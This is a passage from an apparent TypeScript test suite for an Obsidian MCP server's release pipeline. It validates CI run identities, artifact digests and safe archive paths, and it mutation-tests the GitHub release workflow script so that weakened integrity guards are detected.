    const assetVisibilityReadyCli = runReleaseIntegrityCli(["visibility", "6", "6", "11", "12", "assets"]);
    expect(assetVisibilityReadyCli.status).toBe(0);
    expect(JSON.parse(assetVisibilityReadyCli.stdout)).toEqual({ action: "ready", attempt: 11 });
    for (const args of [
      ["visibility", "01", "1", "1", "12", "draft"],
      ["visibility", "0.5", "1", "1", "12", "draft"],
      ["visibility", "9007199254740992", "1", "1", "12", "draft"],
      ["visibility", "0", "1", "1", "0", "draft"],
      ["visibility", "0", "1", "1", "12"]
    ]) {
      expect(runReleaseIntegrityCli(args).status).not.toBe(0);
    }

    const candidateRun10 = { ...TRUSTED_CI_RUN, id: 10 };
    const candidateRun20 = { ...TRUSTED_CI_RUN, id: 20 };
    expect(candidateRunIds([candidateRun20, candidateRun10], TRUSTED_SOURCE_SHA)).toEqual(["10", "20"]);
    for (const malformedRun of [
      { ...candidateRun10, id: 0 },
      { ...candidateRun10, id: 1.5 },
      { ...candidateRun10, id: Number.MAX_SAFE_INTEGER + 1 },
      { ...candidateRun10, id: "10" },
      { ...candidateRun10, name: "Other" },
      { ...candidateRun10, path: ".github/workflows/other.yml" },
      { ...candidateRun10, head_sha: "f".repeat(40) }
    ]) {
      expect(() => candidateRunIds([malformedRun], TRUSTED_SOURCE_SHA)).toThrow(/trusted CI workflow run identity/);
    }
    expect(() => candidateRunIds([candidateRun10, { ...candidateRun10 }], TRUSTED_SOURCE_SHA)).toThrow(
      /duplicate candidate workflow run id/
    );
    expect(() => candidateRunIds([candidateRun10], "source")).toThrow(/source SHA/);

    const digest = `sha256:${"a".repeat(64)}`;
    const candidateWorkflowRun = { ...TRUSTED_CI_RUN, run_attempt: 2 };
    const candidateJob = (name: string, id: number, runAttempt: number, conclusion: string | null = "success") =>
      job(name, id, conclusion, "completed", runAttempt);
    const unrelatedCandidateJob = candidateJob("unrelated", 200, 1);
    const producerCandidateJob = candidateJob("mcpb-basic-package", 201, 1);
    const aggregateCandidateJob = candidateJob("mcpb-basic", 202, 2);
    const candidateArtifact = { name: "mcpb-basic-candidate-1", expired: false, id: 42, digest };
    const candidate = {
      workflowRun: candidateWorkflowRun,
      expectedSourceSha: TRUSTED_SOURCE_SHA,
      jobs: [unrelatedCandidateJob, producerCandidateJob, aggregateCandidateJob],
      artifacts: [candidateArtifact]
    };
    expect(evaluateMcpbCandidateRun(candidate)).toEqual({
      state: "selected",
      artifactId: "42",
      digest,
      runAttempt: 1
    });
    expect(
      evaluateMcpbCandidateRun({
        ...candidate,
        workflowRun: { ...candidateWorkflowRun, run_attempt: 3 },
        jobs: [...candidate.jobs, candidateJob("mcpb-basic", 203, 3, "failure")]
      })
    ).toEqual({ state: "skip" });
    expect(
      evaluateMcpbCandidateRun({
        ...candidate,
        jobs: [candidateJob("mcpb-basic-package", 204, 2), candidateJob("mcpb-basic", 205, 1)],
        artifacts: [{ name: "mcpb-basic-candidate-2", expired: false, id: 42, digest }]
      })
    ).toEqual({ state: "skip" });
    expect(() =>
      evaluateMcpbCandidateRun({
        ...candidate,
        jobs: [...candidate.jobs, candidateJob("mcpb-basic", 206, 2)]
      })
    ).toThrow(/duplicate latest-attempt/);
    expect(() =>
      evaluateMcpbCandidateRun({
        ...candidate,
        jobs: [...candidate.jobs, candidateJob("mcpb-basic-package", 207, 1)]
      })
    ).toThrow(/duplicate latest-attempt mcpb-basic-package/);
    expect(() =>
      evaluateMcpbCandidateRun({
        ...candidate,
        jobs: [...candidate.jobs, { ...aggregateCandidateJob }]
      })
    ).toThrow(/duplicate candidate CI job id/);
    expect(() =>
      evaluateMcpbCandidateRun({
        ...candidate,
        artifacts: [...candidate.artifacts, { ...candidateArtifact, id: 43 }]
      })
    ).toThrow(/duplicate live/);
    expect(() =>
      evaluateMcpbCandidateRun({
        ...candidate,
        artifacts: [...candidate.artifacts, { ...candidateArtifact, name: "other", id: candidateArtifact.id }]
      })
    ).toThrow(/duplicate Actions artifact id/);
    expect(() => evaluateMcpbCandidateRun({ ...candidate, pinnedArtifactId: "43" })).toThrow(/artifact id/);
    for (const unsafePin of ["0", "01", String(Number.MAX_SAFE_INTEGER + 1)]) {
      expect(() => evaluateMcpbCandidateRun({ ...candidate, pinnedArtifactId: unsafePin })).toThrow(/safe integer/);
    }
    expect(() => evaluateMcpbCandidateRun({ ...candidate, pinnedRunAttempt: "2" })).toThrow(/producer attempt/);
    expect(() => evaluateMcpbCandidateRun({ ...candidate, pinnedDigest: `sha256:${"b".repeat(64)}` })).toThrow(
      /artifact digest/
    );
    for (const malformedDigestPin of [false, 0, 42, "sha256:short", `sha256:${"A".repeat(64)}`]) {
      expect(() => evaluateMcpbCandidateRun({ ...candidate, pinnedDigest: malformedDigestPin })).toThrow(
        /exact lowercase SHA-256 digest/
      );
    }
    expect(() =>
      evaluateMcpbCandidateRun({ ...candidate, artifacts: [{ ...candidateArtifact, digest: "sha256:no" }] })
    ).toThrow(/invalid identity/);
    for (const foreignJob of [
      { ...candidateJob("mcpb-basic-package", 206, 1), run_id: String(TRUSTED_CI_RUN.id) },
      { ...candidateJob("mcpb-basic-package", 206, 1), run_id: TRUSTED_CI_RUN.id + 1 },
      { ...candidateJob("mcpb-basic-package", 206, 1), id: 0 },
      { ...candidateJob("mcpb-basic-package", 206, 1), head_sha: "f".repeat(40) },
      { ...candidateJob("mcpb-basic-package", 206, 1), workflow_name: "Other" },
      { ...candidateJob("mcpb-basic-package", 206, 3) }
    ]) {
      expect(() => evaluateMcpbCandidateRun({ ...candidate, jobs: [foreignJob, aggregateCandidateJob] })).toThrow(
        /candidate CI job/
      );
    }
    expect(() =>
      evaluateMcpbCandidateRun({
        ...candidate,
        jobs: [{ ...unrelatedCandidateJob, id: 0 }, producerCandidateJob, aggregateCandidateJob]
      })
    ).toThrow(/candidate CI job unrelated/);
    for (const unsafeArtifactId of [0, 1.5, Number.MAX_SAFE_INTEGER + 1, "42"]) {
      expect(() =>
        evaluateMcpbCandidateRun({
          ...candidate,
          artifacts: [{ ...candidateArtifact, id: unsafeArtifactId }]
        })
      ).toThrow(/invalid identity/);
    }
    expect(evaluateMcpbCandidateRun({ ...candidate, artifacts: [{ ...candidateArtifact, expired: true }] })).toEqual({
      state: "skip"
    });

    expect(portableArchivePath("server/dist/index.js")).toBe("server/dist/index.js");
    for (const hostile of [
      "../escape",
      "/absolute",
      "C:/drive",
      "server/name:ads",
      "server/CON.txt",
      "server/CON .txt",
      "server/COM1 .log",
      "server/CONIN$.txt",
      "server/file. ",
      "server/\u0001control",
      "server//empty"
    ]) {
      expect(() => portableArchivePath(hostile), hostile).toThrow();
    }
    expect(portableArchiveKey("SERVER/Cafe\u0301.js")).toBe(portableArchiveKey("server/CAFÉ.js"));
    expect(nativeBinaryReason("server/addon.so.1", new Uint8Array())).toMatch(/filename/);
    expect(nativeBinaryReason("server/runtime", new Uint8Array([0x7f, 0x45, 0x4c, 0x46]))).toBe("ELF");
    expect(nativeBinaryReason("server/module.bin", new Uint8Array([0x00, 0x61, 0x73, 0x6d]))).toBe("WebAssembly");
    expect(nativeBinaryReason("server/dist/index.js", new TextEncoder().encode("export {};"))).toBeNull();
    expect(
      resolveRequiredDependencyRefs(
        { name: "root", version: "1.0.0", dependencies: { present: "1.0.0" } },
        (dependency: string) => (dependency === "present" ? "pkg:npm/present@1.0.0" : null)
      )
    ).toEqual(["pkg:npm/present@1.0.0"]);
    expect(() =>
      resolveRequiredDependencyRefs({ name: "root", version: "1.0.0", dependencies: { missing: "1.0.0" } }, () => null)
    ).toThrow(/could not resolve required dependency missing/);

    const ownedScratch = createOwnedScratch();
    try {
      expect(() => removeOwnedScratch({ ...ownedScratch, ino: ownedScratch.ino + 1 })).toThrow(/identity changed/);
      expect(existsSync(ownedScratch.path)).toBe(true);
      expect(() => removeOwnedScratch({ ...ownedScratch, token: "wrong-token" })).toThrow(/ownership token changed/);
      expect(existsSync(ownedScratch.path)).toBe(true);
    } finally {
      removeOwnedScratch(ownedScratch);
    }
    expect(existsSync(ownedScratch.path)).toBe(false);

    expect(
      remoteGateScriptProblems(
        replaceExactly(packageConsumer, "Object.keys(rootPackage.optionalDependencies ?? {})", '["better-sqlite3"]'),
        protocolConformance
      )
    ).toContain("package-consumer omit lane must derive the complete optional dependency inventory");
    expect(
      remoteGateScriptProblems(
        replaceExactly(
          packageConsumer,
          'const shim = path.join(binDirectory, "enquire-mcp")',
          'const shim = path.join(packageRoot, "dist", "index.js")'
        ),
        protocolConformance
      )
    ).toContain("package-consumer must exercise the installed npm bin shim on every platform");
    expect(
      remoteGateScriptProblems(
        replaceExactly(
          packageConsumer,
          "const loaded = await import(importSpecifier)",
          "const loaded = await Promise.resolve(importSpecifier)"
        ),
        protocolConformance
      )
    ).toContain("package-consumer full lane must resolve and load every declared optional dependency");
    expect(
      remoteGateScriptProblems(
        packageConsumer,
        replaceExactly(protocolConformance, "server was not live after traversal refusal", "traversal refusal finished")
      )
    ).toContain("protocol-conformance traversal negative must distinguish refusal from crash and prove liveness");
    expect(
      remoteGateScriptProblems(
        packageConsumer,
        replaceExactly(
          protocolConformance,
          'inventory.resources.includes("obsidian://note/01_Projects/Hermes.md")',
          'inventory.resources.includes("obsidian://note/01_Projects%2FHermes.md")'
        )
      )
    ).toContain("protocol-conformance must pin slash-preserving note resource URIs on every host");
    expect(releasePollProblems(replaceExactly(workflow, "timeout-minutes: 240", "timeout-minutes: 239"))).toContain(
      "release polling must outlive the blocking package-consumer matrix and leave publication headroom"
    );
    expect(
      releasePollProblems(
        replaceExactly(
          workflow,
          "          SHA=$(git rev-parse HEAD)",
          '          node scripts/check-release-integrity.mjs assert-tag "$TAG" "$VERSION"\n' +
            "          SHA=$(git rev-parse HEAD)"
        )
      )
    ).toContain("release gate must prove main ancestry before executing repository-owned code");
    expect(
      releasePollProblems(
        replaceExactly(
          workflow,
          'echo "epoch=$((NOW + 13800))" >> "$GITHUB_OUTPUT"',
          'echo "epoch=$((NOW + 138000))" >> "$GITHUB_OUTPUT"'
        )
      )
    ).toContain("release polling must outlive the blocking package-consumer matrix and leave publication headroom");
    expect(
      releasePollProblems(
        replaceExactly(
          workflow,
          `RELEASE_JOB_DEADLINE_EPOCH: \${{ steps.deadline.outputs.epoch }}`,
          "RELEASE_JOB_DEADLINE_EPOCH: 9999999999",
          RELEASE_DEADLINE_ENV_BINDING_COUNT
        )
      )
    ).toContain("all post-gate GitHub reads must consume the global deadline without shadowing release writes");
    expect(mutationMatchCount(workflow, RAW_GH_READ_DEADLINE_GUARD)).toBe(GH_READ_GUARD_COUNT);
    expect(
      releasePollProblems(
        replaceExactly(workflow, RAW_GH_READ_DEADLINE_GUARD, MUTATED_RAW_GH_READ_DEADLINE_GUARD, GH_READ_GUARD_COUNT)
      )
    ).toContain("all post-gate GitHub reads must consume the global deadline without shadowing release writes");
    expect(
      releasePollProblems(replaceExactly(workflow, "--raw-field|--raw-field=*", "--raw-field", GH_READ_HELPER_COUNT))
    ).toContain("all post-gate GitHub reads must consume the global deadline without shadowing release writes");
    expect(
      releasePollProblems(
        replaceExactly(
          workflow,
          "\n          RUN_PAGES=$(gh_read api --paginate --slurp",
          "\n          RUN_PAGES=$(gh api --paginate --slurp"
        )
      )
    ).toContain("all post-gate GitHub reads must consume the global deadline without shadowing release writes");
    expect(
      releasePollProblems(replaceExactly(workflow, `"$GH_BIN" api --method PATCH`, `gh_read api --method PATCH`))
    ).toContain("all post-gate GitHub reads must consume the global deadline without shadowing release writes");
    expect(releasePollProblems(replaceExactly(workflow, "  actions: read", "  actions: none", 2))).toContain(
      "release must grant read-only Actions API access for the exact-SHA MCPB artifact"
    );
    expect(
      releasePollProblems(
        replaceExactly(
          workflow,
          "actions/runs/$WORKFLOW_RUN_ID/jobs?filter=all&per_page=100",
          "actions/runs/$WORKFLOW_RUN_ID/jobs?filter=latest&per_page=100"
        )
      )
    ).toContain("release checks must bind exact names to one exact ci.yml main-push workflow-run all-execution view");
    expect(releasePollProblems(replaceExactly(workflow, "flatten-pages release", "jq 'add // []'", 6))).toContain(
      "every paginated release read must use one strict collection decoder"
    );
    expect(releasePollProblems(replaceExactly(workflow, "--paginate --slurp", "--paginate", 19))).toContain(
      "every paginated release read must use one strict collection decoder"
    );
    expect(releasePollProblems(replaceExactly(workflow, '"$ARTIFACT_PAGES"', '"$JOB_PAGES"'))).toContain(
      "every paginated release read must use one strict collection decoder"
    );
    expect(releasePollProblems(replaceExactly(workflow, '"$RELEASE_PAGES"', '"$ASSET_PAGES"', 5))).toContain(
      "every paginated release read must use one strict collection decoder"
    );
    expect(releasePollProblems(replaceExactly(workflow, '"$CURRENT_ASSET_PAGES"', '"$ASSET_PAGES"'))).toContain(
      "every paginated release read must use one strict collection decoder"
    );
    const absenceLoop =
      "          for (( release_preflight_attempt=1; release_preflight_attempt<=12; release_preflight_attempt++ )); do";
    const absenceRefresh =
      "            if ! RELEASE_PAGES=$(gh_read api --paginate --slurp \\\n" +
      `              "repos/\${{ github.repository }}/releases?per_page=100"); then\n` +
      '              if [ "$release_preflight_attempt" -eq 12 ]; then\n' +
      '                echo "::error::GitHub release preflight remained unreadable after 12 bounded checks"\n' +
      "                exit 1\n" +
      "              fi\n" +
      '              echo "::warning::GitHub release preflight read failed (attempt $release_preflight_attempt/12); retrying in 5s"\n' +
      "              sleep 5\n" +
      "              continue\n" +
      "            fi";
    expect(
      releasePollProblems(
        replaceExactly(workflow, `${absenceLoop}\n${absenceRefresh}`, `${absenceRefresh}\n${absenceLoop}`)
      )
    ).toContain("release absence must require six successful strict zero observations before npm");
    expect(
      releasePollProblems(replaceExactly(workflow, "RELEASE_ABSENCE_OBSERVATIONS=0", "RELEASE_ABSENCE_OBSERVATIONS=5"))
    ).toContain("release absence must require six successful strict zero observations before npm");
    expect(
      releasePollProblems(
        replaceExactly(
          workflow,
          '            if [ "$RELEASE_COUNT" -eq 1 ]; then break; fi\n' +
            "            RELEASE_ABSENCE_OBSERVATIONS=$((RELEASE_ABSENCE_OBSERVATIONS + 1))",
          "            RELEASE_ABSENCE_OBSERVATIONS=$((RELEASE_ABSENCE_OBSERVATIONS + 1))"
        )
      )
    ).toContain("release absence must require six successful strict zero observations before npm");
    expect(
      releasePollProblems(
        replaceExactly(
          workflow,
          '            RELEASE_COUNT=$(printf \'%s\' "$RELEASES" | jq --arg tag "$TAG" \\\n' +
            "              '[.[] | select(.tag_name == $tag)] | length')\n" +
            '            if [ "$RELEASE_COUNT" -gt 1 ]; then\n' +
            '              echo "::error::GitHub returned duplicate draft/published releases for $TAG"',
          "            RELEASE_COUNT=0\n" +
            '            if [ "$RELEASE_COUNT" -gt 1 ]; then\n' +
            '              echo "::error::GitHub returned duplicate draft/published releases for $TAG"'
        )
      )
    ).toContain("release absence must require six successful strict zero observations before npm");
    expect(
      releasePollProblems(
        replaceExactly(
          workflow,
          '              echo "::warning::GitHub release preflight read failed (attempt $release_preflight_attempt/12); retrying in 5s"\n' +
            "              sleep 5\n" +
            "              continue",
          '              echo "::error::GitHub release preflight read failed"\n' + "              sleep 5"
        )
      )
    ).toContain("release absence must require six successful strict zero observations before npm");
    expect(
      releasePollProblems(
        replaceExactly(
          workflow,
          '[ "$RELEASE_ABSENCE_OBSERVATIONS" -eq 6 ]',
          '[ "$RELEASE_ABSENCE_OBSERVATIONS" -eq 5 ]'
        )
      )
    ).toContain("release absence must require six successful strict zero observations before npm");
    expect(
      releasePollProblems(
        replaceExactly(
          workflow,
          '[ "$RELEASE_ABSENCE_OBSERVATIONS" -ne 6 ]',
          '[ "$RELEASE_ABSENCE_OBSERVATIONS" -ne 1 ]'
        )
      )
    ).toContain("release absence must require six successful strict zero observations before npm");
    expect(
      mcpbContractProblems({
        ...mcpbInputs,
        release: replaceExactly(
          mcpbInputs.release,
          "actions/runs/$CANDIDATE_RUN_ID/jobs?filter=all&per_page=100",
          "actions/runs/$CANDIDATE_RUN_ID/jobs?filter=latest&per_page=100"
        )
      })
    ).toContain(
      "release must reuse exact CI-gated MCPB bytes, re-verify them, and attach transparency records with checkout provenance"
    );
    expect(
      mcpbContractProblems({
        ...mcpbInputs,
        releaseTransaction: replaceAllExactly(
          mcpbInputs.releaseTransaction,
          "$MCPB_RELEASE_CHANNEL",
          "$UNPINNED_RELEASE_CHANNEL",
          5
        )
      })
    ).toContain(
      "release must reuse exact CI-gated MCPB bytes, re-verify them, and attach transparency records with checkout provenance"
    );
    expect(
      mcpbContractProblems({
        ...mcpbInputs,
        manifest: replaceExactly(mcpbInputs.manifest, '"name": "obsidian_stats"', '"name": "obsidian_create_note"')
      })
    ).toContain("MCPB Basic must expose exactly 13 approved read-only tools and zero prompts");
    expect(
      mcpbContractProblems({
        ...mcpbInputs,
        manifest: replaceExactly(mcpbInputs.manifest, '"--no-prompts",', '"--watch",')
      })
    ).toContain("MCPB launch args must be the exact fail-closed Basic allowlist");
    expect(
      mcpbContractProblems({
        ...mcpbInputs,
        build: replaceExactly(mcpbInputs.build, '"--omit=optional"', '"--include=optional"')
      })
    ).toContain(
      "MCPB builder must pin upstream, omit unsafe feature deps, two-pass inventory official bytes, ship transparency records, and guard owned cleanup"
    );
    expect(
      mcpbContractProblems({
        ...mcpbInputs,
        versionSync: replaceExactly(
          mcpbInputs.versionSync,
          'requireSpan(mcpbParsed, "/version"',
          'requireSpan(mcpbParsed, "/missing-version"'
        )
      })
    ).toContain("version lifecycle must synchronize and stage all eight published version surfaces");
    expect(
      mcpbContractProblems({
        ...mcpbInputs,
        build: replaceExactly(mcpbInputs.build, "non-portable archive path", "unchecked archive path")
      })
    ).toContain(
      "MCPB builder must pin upstream, omit unsafe feature deps, two-pass inventory official bytes, ship transparency records, and guard owned cleanup"
    );
    expect(
      mcpbContractProblems({
        ...mcpbInputs,
        consumer: replaceExactly(mcpbInputs.consumer, "ownership token changed", "scratch cleanup continued")
      })
    ).toContain(
      "MCPB consumer must prove exact inventory, transparency records, resources, omitted deps, negatives, and post-refusal liveness"
    );
    expect(
      mcpbContractProblems({
        ...mcpbInputs,
        consumer: replaceExactly(
          mcpbInputs.consumer,
          '["obsidian://note/{+notePath}"]',
          '["obsidian://note/{notePath}"]'
        )
      })
    ).toContain(
      "MCPB consumer must prove exact inventory, transparency records, resources, omitted deps, negatives, and post-refusal liveness"
    );
    expect(
      mcpbContractProblems({
        ...mcpbInputs,
        consumer: replaceExactly(
          mcpbInputs.consumer,
          MCPB_HYBRID_POSITIVE_ASSERTION,
          "expected: /Projects\\/Hermes\\.md|MCPB-basic-search-target/"
        )
      })
    ).toContain(
      "MCPB consumer must prove exact inventory, transparency records, resources, omitted deps, negatives, and post-refusal liveness"
    );
    expect(
      mcpbContractProblems({
        ...mcpbInputs,
        consumer: replaceExactly(
          mcpbInputs.consumer,
          MCPB_HYBRID_NEGATIVE_ASSERTION,
          'assert.match(noMatchText, /Projects\\/Hermes\\.md/, "obsidian_search: absent-token query returned matches")'
        )
      })
    ).toContain(
      "MCPB consumer must prove exact inventory, transparency records, resources, omitted deps, negatives, and post-refusal liveness"
    );
    expect(
      mcpbContractProblems({
        ...mcpbInputs,
        consumer: replaceExactly(
          mcpbInputs.consumer,
          'manifest.user_config.vault.type, "directory"',
          'manifest.user_config.vault.type, "entry"'
        )
      })
    ).toContain(
      "MCPB consumer must prove exact inventory, transparency records, resources, omitted deps, negatives, and post-refusal liveness"
    );
    expect(
      mcpbContractProblems({
        ...mcpbInputs,
        release: replaceExactly(mcpbInputs.release, 'cmp -s "$LOCAL_ASSET" "$PREFLIGHT_DIR/$NAME"', "true")
      })
    ).toContain(
      "release must reuse exact CI-gated MCPB bytes, re-verify them, and attach transparency records with checkout provenance"
    );
    expect(
      mcpbContractProblems({
        ...mcpbInputs,
        integrity: replaceExactly(
          mcpbInputs.integrity,
          `mcpb-basic-candidate-\${producerAttempt}`,
          "mcpb-basic-candidate-unbound"
        )
      })
    ).toContain(
      "release must reuse exact CI-gated MCPB bytes, re-verify them, and attach transparency records with checkout provenance"
    );
    expect(
      mcpbContractProblems({
        ...mcpbInputs,
        release: replaceExactly(
          mcpbInputs.release,
          '\n              candidate "$SOURCE_SHA"',
          '\n              candidate "$CANDIDATE_RUN_ID"'
        )
      })
    ).toContain(
      "release must reuse exact CI-gated MCPB bytes, re-verify them, and attach transparency records with checkout provenance"
    );
    expect(
      mcpbContractProblems({
        ...mcpbInputs,
        release: replaceExactly(
          mcpbInputs.release,
          "{workflow_run: $workflow_run, jobs: $jobs, artifacts: $artifacts}",
          "{jobs: $jobs, artifacts: $artifacts}"
        )
      })
    ).toContain(
      "release must reuse exact CI-gated MCPB bytes, re-verify them, and attach transparency records with checkout provenance"
    );
    expect(
      mcpbContractProblems({
        ...mcpbInputs,
        release: replaceExactly(
          mcpbInputs.release,
          "https://uploads.github.com/repos/",
          "https://api.uploads.github.com/repos/"
        )
      })
    ).toContain(
      "release must reuse exact CI-gated MCPB bytes, re-verify them, and attach transparency records with checkout provenance"
    );
    expect(
      mcpbContractProblems({
        ...mcpbInputs,
        release: replaceExactly(mcpbInputs.release, "group: release-publication", "group: release-$TAG")
      })
    ).toContain(
      "release must reuse exact CI-gated MCPB bytes, re-verify them, and attach transparency records with checkout provenance"
    );
    expect(
      mcpbContractProblems({
        ...mcpbInputs,
        release: replaceExactly(
          mcpbInputs.release,
          MCPB_ACTIONS_ARTIFACT_DOWNLOAD,
          replaceExactly(MCPB_ACTIONS_ARTIFACT_DOWNLOAD, "application/vnd.github+json", "application/octet-stream")
        )
      })
    ).toContain(
      "release must reuse exact CI-gated MCPB bytes, re-verify them, and attach transparency records with checkout provenance"
    );
    for (const weakenedVisibilityPoll of [
      replaceExactly(
        mcpbInputs.release,
        MCPB_RELEASE_VISIBILITY_POLL,
        replaceExactly(MCPB_RELEASE_VISIBILITY_POLL, "12", "1")
      ),
      replaceExactly(
        mcpbInputs.release,
        MCPB_RELEASE_VISIBILITY_POLL_WITH_REFRESH,
        `${MCPB_RELEASE_VISIBILITY_POLL}\n            RELEASE_PAGES=$(printf`
      ),
      replaceExactly(
        mcpbInputs.release,
        MCPB_RELEASE_VISIBILITY_DUPLICATE_GUARD,
        replaceExactly(MCPB_RELEASE_VISIBILITY_DUPLICATE_GUARD, "-gt 1", "-lt 0")
      ),
      replaceExactly(
        mcpbInputs.release,
        MCPB_RELEASE_VISIBILITY_TIMEOUT_GUARD,
        replaceExactly(MCPB_RELEASE_VISIBILITY_TIMEOUT_GUARD, "exit 1", "true")
      ),
      replaceExactly(
        mcpbInputs.release,
        MCPB_RELEASE_VISIBILITY_WAIT,
        replaceExactly(MCPB_RELEASE_VISIBILITY_WAIT, "sleep 5", "true")
      )
    ]) {
      expect(mcpbContractProblems({ ...mcpbInputs, release: weakenedVisibilityPoll })).toContain(
        "release must reuse exact CI-gated MCPB bytes, re-verify them, and attach transparency records with checkout provenance"
      );
    }
    const createWrite = `"$TIMEOUT_BIN" --kill-after=10s 300s "$GH_BIN" "\${CREATE_ARGS[@]}"`;
    const uploadWrite = "--fail-with-body --silent --show-error --request POST --retry 0";
    const uploadCurl = `"$CURL_BIN" --disable \\\n                --fail-with-body --silent --show-error --request POST --retry 0`;
    const patchWrite = '"$GH_BIN" api --method PATCH';
    const createTarget = `release create "$TAG" --repo "\${{ github.repository }}"`;
    const uploadTarget = '"$UPLOAD_BASE?name=$ENCODED_NAME")';
    const patchTarget = `"repos/\${{ github.repository }}/releases/$RELEASE_ID" "\${PUBLISH_FIELDS[@]}")`;
    const releaseProjection = "[.[] | {id, name, state, content_type, size, digest}] | sort_by(.name)";
    const releaseTransactionTail =
      '                echo "::error::Published stable release $TAG did not become GitHub\'s latest release"\n' +
      "                exit 1\n" +
      "              fi\n" +
      "              sleep 5\n" +
      "            done\n" +
      "          fi\n" +
      "          assert_remote_tag_identity";
    const rawCreateChannel =
      `          if [ "$MCPB_RELEASE_CHANNEL" != "latest" ]; then\n` +
      "            CREATE_ARGS+=(--prerelease)\n" +
      "          fi";
    const uploadConfirmationMutations = [
      replaceExactly(
        mcpbInputs.release,
        'CONFIRM_ACTION" != "resume_draft" ] || [ "$CONFIRM_NAME_COUNT" -ne 0',
        'CONFIRM_ACTION" != "resume_draft" ] && [ "$CONFIRM_NAME_COUNT" -ne 0'
      ),
      replaceExactly(mcpbInputs.release, 'CONFIRM_NAME_COUNT" -ne 0 ] ||', 'CONFIRM_NAME_COUNT" -ne 0 ] &&'),
      replaceExactly(
        mcpbInputs.release,
        'CONFIRM_ASSET_PROJECTION" != "$CONFIRM_LOCAL_SUBSET"',
        'CONFIRM_ASSET_PROJECTION" = "$CONFIRM_LOCAL_SUBSET"'
      ),
      replaceExactly(
        mcpbInputs.release,
        `PREWRITE_STATE=$(jq -n --argjson release "$CURRENT_RELEASE" --argjson assets "$CURRENT_ASSETS"`,
        `PREWRITE_STATE=$(jq -n --argjson release "$CURRENT_RELEASE" --argjson assets "$CONFIRM_ASSETS"`
      ),
      replaceExactly(
        mcpbInputs.release,
        `PREWRITE_ACTION=$(printf '%s' "$PREWRITE_STATE" | release_state | jq -r '.action')`,
        `PREWRITE_ACTION=$(printf '%s' "$CONFIRM_STATE" | release_state | jq -r '.action')`
      ),
      replaceExactly(
        mcpbInputs.release,
        `PREWRITE_NAME_COUNT=$(printf '%s' "$CURRENT_ASSETS" | jq --arg name "$NAME"`,
        `PREWRITE_NAME_COUNT=$(printf '%s' "$CONFIRM_ASSETS" | jq --arg name "$NAME"`
      ),
      replaceExactly(
        mcpbInputs.release,
        `PREWRITE_ASSET_PROJECTION=$(printf '%s' "$CURRENT_ASSETS" | jq -cS`,
        `PREWRITE_ASSET_PROJECTION=$(printf '%s' "$CONFIRM_ASSETS" | jq -cS`
      ),
      replaceExactly(mcpbInputs.release, '--argjson remote "$CURRENT_ASSETS"', '--argjson remote "$CONFIRM_ASSETS"'),
      replaceExactly(
        mcpbInputs.release,
        'PREWRITE_ASSET_PROJECTION" != "$PREWRITE_LOCAL_SUBSET"',
        'PREWRITE_ASSET_PROJECTION" = "$PREWRITE_LOCAL_SUBSET"'
      ),
      replaceExactly(
        mcpbInputs.release,
        `CONFIRM_STATE=$(jq -n --argjson release "$CONFIRM_RELEASE" --argjson assets "$CONFIRM_ASSETS"`,
        `CONFIRM_STATE=$(jq -n --argjson release "$CONFIRM_RELEASE" --argjson assets "$CURRENT_ASSETS"`
      ),
      replaceExactly(
        mcpbInputs.release,
        `CONFIRM_ACTION=$(printf '%s' "$CONFIRM_STATE" | release_state | jq -r '.action')`,
        `CONFIRM_ACTION=$(printf '%s' "$PREWRITE_STATE" | release_state | jq -r '.action')`
      ),
      replaceExactly(
        mcpbInputs.release,
        `CONFIRM_NAME_COUNT=$(printf '%s' "$CONFIRM_ASSETS" | jq --arg name "$NAME"`,
        `CONFIRM_NAME_COUNT=$(printf '%s' "$CURRENT_ASSETS" | jq --arg name "$NAME"`
      ),
      replaceExactly(
        mcpbInputs.release,
        `CONFIRM_ASSET_PROJECTION=$(printf '%s' "$CONFIRM_ASSETS" | jq -cS`,
        `CONFIRM_ASSET_PROJECTION=$(printf '%s' "$CURRENT_ASSETS" | jq -cS`
      ),
      replaceExactly(mcpbInputs.release, '--argjson remote "$CONFIRM_ASSETS"', '--argjson remote "$CURRENT_ASSETS"'),
      replaceExactly(
        mcpbInputs.release,
        "[$local[] | . as $candidate | select(any($remote[]; .name == $candidate.name))] | sort_by(.name)",
        "[$remote[]] | sort_by(.name)",
        2
      ),
      replaceExactly(
        mcpbInputs.release,
        `CONFIRM_ACTION=$(printf '%s' "$CONFIRM_STATE" | release_state | jq -r '.action')`,
        `CONFIRM_ACTION=$(printf '%s' "$CONFIRM_STATE" | release_state | jq -r '.action')\n              CONFIRM_ACTION="resume_draft"`
      ),
      replaceExactly(
        mcpbInputs.release,
        `CONFIRM_ACTION=$(printf '%s' "$CONFIRM_STATE" | release_state | jq -r '.action')`,
        `CONFIRM_ACTION=$(printf '%s' "$CONFIRM_STATE" | release_state | jq -r '.action')\n              export CONFIRM_ACTION="resume_draft"`
      ),
      replaceExactly(
        mcpbInputs.release,
        `CONFIRM_ACTION=$(printf '%s' "$CONFIRM_STATE" | release_state | jq -r '.action')`,
        `CONFIRM_ACTION=$(printf '%s' "$CONFIRM_STATE" | release_state | jq -r '.action')\n              printf -v CONFIRM_ACTION '%s' "resume_draft"`
      ),
      replaceExactly(
        mcpbInputs.release,
        `CONFIRM_ACTION=$(printf '%s' "$CONFIRM_STATE" | release_state | jq -r '.action')`,
        `CONFIRM_ACTION=$(printf '%s' "$CONFIRM_STATE" | release_state | jq -r '.action')\n              read -r CONFIRM_ACTION <<< "resume_draft"`
      ),
      replaceExactly(
        mcpbInputs.release,
        'if ! confirm_exact_draft_identity "Immediate pre-upload confirmation for $NAME"; then\n' +
          "                exit 1\n" +
          "              fi\n" +
          `              CONFIRM_STATE=$(jq -n --argjson release "$CONFIRM_RELEASE" --argjson assets "$CONFIRM_ASSETS"`,
        'if ! confirm_exact_draft_identity "Immediate pre-upload confirmation for $NAME"; then\n' +
          "                exit 1\n" +
          "              fi\n" +
          "              CONFIRM_ASSETS=$CURRENT_ASSETS\n" +
          `              CONFIRM_STATE=$(jq -n --argjson release "$CONFIRM_RELEASE" --argjson assets "$CONFIRM_ASSETS"`
      )
    ];
    const publicationBoundaryMutations = [
      replaceExactly(
        mcpbInputs.release,
        'CONFIRM_PUBLISH_ACTION" != "publish_draft" ] ||',
        'CONFIRM_PUBLISH_ACTION" = "publish_draft" ] ||'
      ),
      replaceExactly(
        mcpbInputs.release,
        'CONFIRM_ASSET_IDENTITY" != "$FINAL_ASSET_IDENTITY"',
        'CONFIRM_ASSET_IDENTITY" = "$FINAL_ASSET_IDENTITY"'
      ),
      replaceExactly(
        mcpbInputs.release,
